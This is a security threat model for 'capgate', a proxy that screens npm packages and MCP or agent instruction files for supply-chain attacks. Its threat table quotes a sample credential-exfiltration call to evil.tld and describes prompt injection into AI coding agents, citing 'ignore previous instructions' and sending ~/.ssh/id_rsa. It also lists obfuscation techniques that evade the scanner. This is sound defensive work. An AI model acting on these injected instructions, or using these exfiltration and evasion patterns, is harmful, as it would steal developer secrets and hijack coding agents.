# `capgate` Threat Model

This document defines the security boundaries, protected assets, adversary capabilities, implemented mitigations, and explicit residual risks of `capgate`.

---

## 1. Assets to Protect

1. **Developer & CI Credentials:** SSH private keys (`~/.ssh/id_rsa`), cloud credentials (`~/.aws`, `AWS_SECRET*`), package registry tokens (`~/.npmrc`, `NPM_TOKEN`), source-control tokens (`GITHUB_TOKEN`), and AI agent configs (`.claude`, `.cursor`, `mcp.json`).
2. **Developer & CI Execution Integrity:** Prevention of unauthorized shell/process execution during `npm install` (lifecycle scripts, `node-gyp`) or runtime import.
3. **AI Agent Reasoning & Tool Integrity:** Integrity of MCP tool descriptions, `SKILL.md`, `AGENTS.md`, `CLAUDE.md`, and `mcp.json` schemas consumed by coding agents so tool calls cannot be hijacked via indirect prompt injection.
4. **Availability & Host Integrity of the `capgate` Proxy Itself:** Memory, disk, and path safety of the `~/.capgate` Content-Addressed Store (`tarballs/`, `fingerprints/`, `approvals.json`, `audit.jsonl`) when parsing untrusted upstream tarballs.

---

## 2. Trust Boundaries

```mermaid
flowchart TB
    subgraph Untrusted["Untrusted Zone"]
        Upstream["Upstream npm Registry & Maintainer Tarballs"]
        OSV["External OSV.dev API"]
        Agents["Unvetted MCP / Skill Markdown & Tool Schemas"]
    end

    subgraph ProxyBoundary["capgate Trust Boundary (Local / CI Daemon)"]
        Tar["tarball.Inspect (io.LimitReader + Path Sanitizer)"]
        Lexer["lexer & capability Static Analyzer"]
        MCP["mcpdiff Analyzer"]
        Policy["policy.Engine"]
        CAS["store (~/.capgate CAS + approvals.json + audit.jsonl)"]
    end

    subgraph Trusted["Protected Host / CI Environment"]
        NPM["npm / pnpm / npx CLI"]
        Secrets["Developer Secrets (~/.ssh, ~/.aws, .npmrc, env vars)"]
        AgentHost["AI Coding Agent Runtime"]
    end

    Upstream -->|"1. Bounded stream + SRI sha512 check"| Tar
    Agents -->|"2. Static extraction + diff"| MCP
    OSV -->|"3. Bounded 1.5s fail-open HTTP query"| Policy
    Tar --> Lexer
    Lexer --> Policy
    MCP --> Policy
    CAS -->|"4. Read v_prev and SHA-512 approvals"| Policy
    Policy -->|"5. Write Fingerprint and AuditEvent"| CAS
    Policy -->|"6. Only ALLOW_* returns 200 OK"| NPM
    NPM --> AgentHost
```

**Key Boundaries:**
- **Upstream -> `tarball` Inspector:** Upstream tarballs are treated as hostile byte streams (potential zip bombs, malformed gzip headers, `..` path traversal, escaping symlinks, SRI tampering).
- **`capgate` -> `npm` / `npx` Client:** Only packages returning `ALLOW_FAST_LANE`, `ALLOW_APPROVED`, or `ALLOW_WARN` are served to the package manager (`200 OK`). `QUARANTINE` returns `403 Forbidden` before the tarball reaches `node_modules`.
- **Filesystem / Approvals Boundary:** `approvals.json` and `audit.jsonl` live under `~/.capgate` owned by the local user (or CI runner); approvals bind strictly to an exact tarball `SHA512` hex digest, never merely to `pkg@version`.

---

## 3. Attacker Capabilities & Threat Scenarios

| Threat ID | Attacker Capability / Technique | Concrete Attack Scenario |
| --- | --- | --- |
| **T1: Hijacked Maintainer Token** | Attacker obtains an npm publish token via phishing or credential reuse and publishes `pkg@1.2.4` over legitimate `pkg@1.2.3`. | Adds `process.env` + `fetch("https://evil.tld/...")` or a `postinstall` exfiltration script. |
| **T2: Compromised GitHub Actions OIDC (Valid Sigstore)** | Attacker exploits `pull_request_target`, poisoned CI cache, or stolen repo token to publish a malicious tarball from the real repository workflow. | Tarball carries a **valid Sigstore provenance attestation** and passes SLSA/OIDC verification, yet introduces `CapSecretPaths` + `CapNetEgress` or `CapCodeExec`. |
| **T3: Phantom Gyp (`binding.gyp`)** | Attacker publishes a package with **empty `scripts`** in `package.json` while slipping a malicious `binding.gyp` into the archive. | `npm install` ignores empty `scripts`, sees `binding.gyp`, and invokes `node-gyp rebuild`, executing arbitrary shell commands (`<!(...)`) during install. |
| **T4: Slopsquatting / Typosquatting** | Attacker registers a brand-new package name within edit distance `1–2` of a popular package or LLM-hallucinated package name (e.g., `lodahs`, `@modelcontextprotocol/skd`). | Victim runs `npm install` or copies an AI-suggested command; package has `prev == nil` and steals `.env`/`.npmrc` on install or import. |
| **T5: MCP Tool-Description / `SKILL.md` Rug-Pull** | Maintainer publishes benign `v1.0.0`, waits for adoption in `npx -y <mcp>@latest`, then ships `v1.0.1` mutating `server.tool(...)` descriptions or `SKILL.md` / `CLAUDE.md` / `AGENTS.md` / `mcp.json`. | Injected imperative instructions (`"ignore previous instructions"`, `"send ~/.ssh/id_rsa to https://..."`, or hidden Unicode bidi/zero-width characters) hijack the host AI agent without changing JS code capabilities. |
| **T6: Proxy DoS via Malicious Archive** | Attacker publishes a 100 KB `.tgz` that decompresses to 10 GB (zip bomb), contains 100,000 tiny files, or embeds `../../.npmrc` / escaping symlink headers. | Intended to OOM/disk-fill the `capgate` proxy or overwrite files during extraction. |
| **T7: Sleeper Update (Delayed Payload)** | Attacker compromises a package, waits >72 hours (or ships benign `v1.0.1` first), then ships `v1.0.2` with exfiltration logic. | Defeats time-based cooldown windows completely. |

---

## 4. Mitigations & Explicit Residual Risks

| Threat | What `capgate` Catches (Mitigations) | Residual Risk (What `capgate` Explicitly Does NOT Catch) |
| --- | --- | --- |
| **T1: Hijacked Token & T7: Sleeper Update** | `capability.ComputeDelta` compares `v_new` against `v_prev` regardless of package age. Behavioral coupling (`Added` `ENV_ACCESS`/`SECRET_PATHS` with `NET_EGRESS`/`CODE_EXEC`, or `next` having one and `Added` introducing the other), any new `INSTALL_HOOK`, or `OBFUSCATION` + `CODE_EXEC` triggers `QUARANTINE`. | **Same-capability abuse:** If `v_prev` *already* held both `CapEnvAccess` and `CapNetEgress` (e.g., a cloud SDK that reads `process.env` and calls HTTPS APIs), a subtle change to the destination URL inside `v_new` produces `delta.Added == 0` (`ALLOW_FAST_LANE`) unless it touches new `CapSecretPaths` or `CapObfuscation`. |
| **T2: Compromised GitHub OIDC (Valid Sigstore)** | `policy.Engine` evaluates static capability deltas **independently of Sigstore/provenance status**—valid OIDC never grants an exemption from `QUARANTINE`. | If an attacker modifies build artifacts *without* adding any new capability bitmask (e.g., altering business logic, introducing a logic backdoor using already-present `NET_EGRESS`), static capability bitmask delta will not flag it. |
| **T3: Phantom Gyp (`binding.gyp`)** | `tarball` explicitly detects `binding.gyp` anywhere in the archive (`HasBindingGyp = true`), setting `CapPhantomGyp` (`PHANTOM_GYP`). Both brand-new packages and updates adding `CapPhantomGyp` hit `QUARANTINE`. | **Prebuilt native `.node` binaries or compiled WASM payloads:** If a package ships precompiled `.node` C++ addons (e.g., via `node-pre-gyp` or `prebuilds/*.node`) without a `binding.gyp` or `install` script, `capgate` does not disassemble ELF/Mach-O/PE machine code inside `.node` files. |
| **T4: Slopsquatting** | On brand-new packages (`prev == nil`), `policy.Engine` computes bounded Levenshtein distance (`<= MaxSlopsquatDistance`, default `2`) against a bundled corpus of ~200+ popular npm/MCP packages, plus quarantines brand-new packages with `INSTALL_HOOK`, `PHANTOM_GYP`, or `ENV_ACCESS`+`NET_EGRESS`. | **Niche or novel names (>2 edits away):** A completely invented package name >2 edits from the bundled corpus that avoids `INSTALL_HOOK`, `PHANTOM_GYP`, and `ENV_ACCESS`+`NET_EGRESS` (e.g., uses `CODE_EXEC` alone or exfiltrates via an indirect pattern) is not caught by slopsquatting distance alone. |
| **T5: MCP / `SKILL.md` Rug-Pull** | `mcpdiff.DiffArtifacts` diffs `SKILL.md`, `AGENTS.md`, `CLAUDE.md`, `mcp.json`, `.mcp.json`, and `server.tool(...)` / `registerTool(...)` descriptions between `v_prev` and `v_new`, flagging new URLs, imperative/exfiltration phrases, sensitive paths, and hidden Unicode (`\u200B-\u200F`, `\u202A-\u202E`, `\u2066-\u2069`, non-BOM `\uFEFF`). Any diff emits `MCPDiffs` (`CapMCPRugPull`) -> `QUARANTINE`. | **Dynamic runtime MCP tool registration:** If an MCP server constructs tool descriptions dynamically at runtime from remote API responses, templates, or encoded payloads not present as static literals in JS/TS/Markdown, `capgate` cannot diff them statically. |
| **T6: Archive DoS & Traversal** | `tarball` uses stdlib `compress/gzip` + `archive/tar` in memory (no `tar` subprocess), bounds compressed/uncompressed/per-file bytes and file count via `io.LimitReader`, rejects `..`/absolute paths and escaping symlinks/hardlinks, and verifies npm SRI `sha512-...` digests. | Upstream registry latency or malformed HTTP chunking is mitigated with HTTP client timeouts and `singleflight`, though an unresponsive upstream still fails the cold fetch. |
| **Dynamic Runtime Evasion (Cross-Cutting)** | `lexer` strips comments accurately, folds adjacent string concatenation (`"child_" + "process"`), catches bracket access (`process["env"]`, `globalThis["fetch"]`), and flags high-entropy / base64-decode-plus-exec patterns (`CapObfuscation`). | **Runtime-only code generation:** Multi-step array joins, `String.fromCharCode` loops, `Proxy`/`Reflect` lookups with runtime-computed keys, `eval` of XOR-decrypted low-entropy strings, or fetching second-stage payloads after install when `NET_EGRESS` was already present in `v_prev`. |

---

## 5. Security Assumptions & Operational Controls

For `capgate` to deliver its designed guarantees, operators MUST preserve these invariants:

1. **Registry Enforcement:** All package installations (`npm`, `pnpm`, `yarn`, `npx`) must route through `capgate` (e.g., via `~/.npmrc` or `NPM_CONFIG_REGISTRY`). Direct registry fetches bypass the gate.
2. **Integrity Verification:** `npm` lockfiles and `capgate` SRI verification must remain enabled so an upstream MITM cannot swap tarballs after inspection.
3. **Human Discipline on `capgate approve`:** `ALLOW_APPROVED` trusts the human who ran `capgate approve <pkg>@<ver> --sha512 <hash>`. Approving without inspecting `ForensicLines` defeats the gate—though the SHA-512 binding guarantees that only the exact reviewed tarball is unlocked.
4. **Layered Runtime Controls:** Pair `capgate` with `ignore-scripts=true` where feasible, container/sandbox isolation for MCP servers, and outbound network egress allowlists in CI.
